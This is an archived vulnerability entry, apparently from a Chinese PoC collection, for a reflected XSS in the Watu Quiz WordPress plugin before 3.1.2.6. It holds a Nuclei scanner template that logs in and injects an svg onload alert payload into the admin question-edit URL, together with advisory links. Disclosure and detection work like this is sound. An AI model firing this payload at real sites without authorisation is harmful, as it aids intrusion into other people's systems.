---
title: 'watu-xss: Watu Quiz < 3.1.2.6 - Cross Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Watu Quiz
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/watu-xss.yaml
biupoc_url: https://poc.biu.life/ti/qmEd7xJl--pbX-jNGWdUuNt-6WTa4euzvUgnhWci1rmlTyWyA_y8FCzSgdkNsREOl7Iby8AYLUH1gnlhdBTw7x6Eg-PMJSkTgEw
references:
- https://wpscan.com/vulnerability/0ba54817-0d32-49b5-b247-9c8fd88b6bca/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/watu-xss.yaml
- https://vdp.patchstack.com/database/wordpress/plugin/watu/vulnerability/wordpress-watu-quiz-plugin-3-1-2-5-reflected-cross-site-scripting-xss-vulnerability
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-watu-quiz-cross-site-scripting-3-1-2-5/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/watu/watu-quiz-3121-3125-reflected-cross-site-scripting
- https://s4e.io/tools/watu-quiz-cross-site-scripting-scanner
- https://wpscan.com/plugin/watu/
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-watu-quiz-cross-site-scripting-3-1-2-5
---

# watu-xss: Watu Quiz < 3.1.2.6 - Cross Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qmEd7xJl--pbX-jNGWdUuNt-6WTa4euzvUgnhWci1rmlTyWyA_y8FCzSgdkNsREOl7Iby8AYLUH1gnlhdBTw7x6Eg-PMJSkTgEw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Watu Quiz
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The Watu Quiz WordPress plugin was affected by a Reflected XSS via question-form.html.php security vulnerability.

## PoC

```yaml
id: watu-xss

info:
  name: Watu Quiz < 3.1.2.6 - Cross Site Scripting
  author: r3Y3r53
  severity: medium
  description: |
    The Watu Quiz WordPress plugin was affected by a Reflected XSS via question-form.html.php security vulnerability.
  remediation: Fixed in version 3.1.2.6
  reference:
    - https://wpscan.com/vulnerability/0ba54817-0d32-49b5-b247-9c8fd88b6bca
    - https://wordpress.org/plugins/watu/
    - https://plugins.trac.wordpress.org/changeset?reponame=&new=2114019%40watu&old=2112579%40watu&
  metadata:
    verified: true
    max-request: 2
  tags: watu,quiz,authenticated,wpscan,xss,vuln

http:
  - raw:
      - |
        POST /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        log={{username}}&pwd={{password}}&wp-submit=Log+In
      - |
        GET wp-admin/admin.php?page=watu_question&question=1&action=edit&quiz=1"><svg/onload=alert(document.domain)>  HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code_2 == 200'
          - 'contains(body_2, "<svg/onload=alert(document.domain)>") && contains(body_2, "watu")'
        condition: and
# digest: 4a0a004730450220541daadb333e71ead3de4128610c152c50668fdd13b79750f70a9071ce0b75c0022100d6e47ac8242247fd16d92a8b87919e9941816fdfcda4886f92f4b3a477359d6f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_watu-xss-watu-quiz-3-1-2-6-cross-site-scripting.yaml`](../../pocs/2025/2025_watu-xss-watu-quiz-3-1-2-6-cross-site-scripting.yaml)


## 参考链接

- https://wpscan.com/vulnerability/0ba54817-0d32-49b5-b247-9c8fd88b6bca/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/watu-xss.yaml
- https://vdp.patchstack.com/database/wordpress/plugin/watu/vulnerability/wordpress-watu-quiz-plugin-3-1-2-5-reflected-cross-site-scripting-xss-vulnerability
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-watu-quiz-cross-site-scripting-3-1-2-5/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/watu/watu-quiz-3121-3125-reflected-cross-site-scripting
- https://s4e.io/tools/watu-quiz-cross-site-scripting-scanner
- https://wpscan.com/plugin/watu/
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-watu-quiz-cross-site-scripting-3-1-2-5
